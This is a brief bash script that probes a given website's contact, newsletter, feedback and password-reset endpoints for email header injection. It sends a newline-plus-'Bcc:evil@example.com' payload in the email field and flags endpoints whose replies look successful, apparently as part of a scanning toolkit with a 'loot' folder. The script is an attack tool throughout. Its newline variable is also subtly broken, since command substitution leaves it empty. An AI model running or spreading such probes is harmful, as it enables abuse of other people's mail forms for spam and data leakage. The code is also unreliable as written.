#!/usr/bin/env bash
set -u; U=${1:?url}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
NL=$(printf '\n')
for E in /contact /api/contact /subscribe /newsletter /api/feedback /forgot; do
  B=$(curl -sk -m 15 -X POST --data-urlencode "email=test@example.com${NL}Bcc:evil@example.com" -d 'name=x' "${U%/}$E" 2>/dev/null)
  if grep -qiE 'sent|thanks|terima|queued|success' <<<"$B"; then echo "SMTP $E"; else echo "-    $E"; fi
done
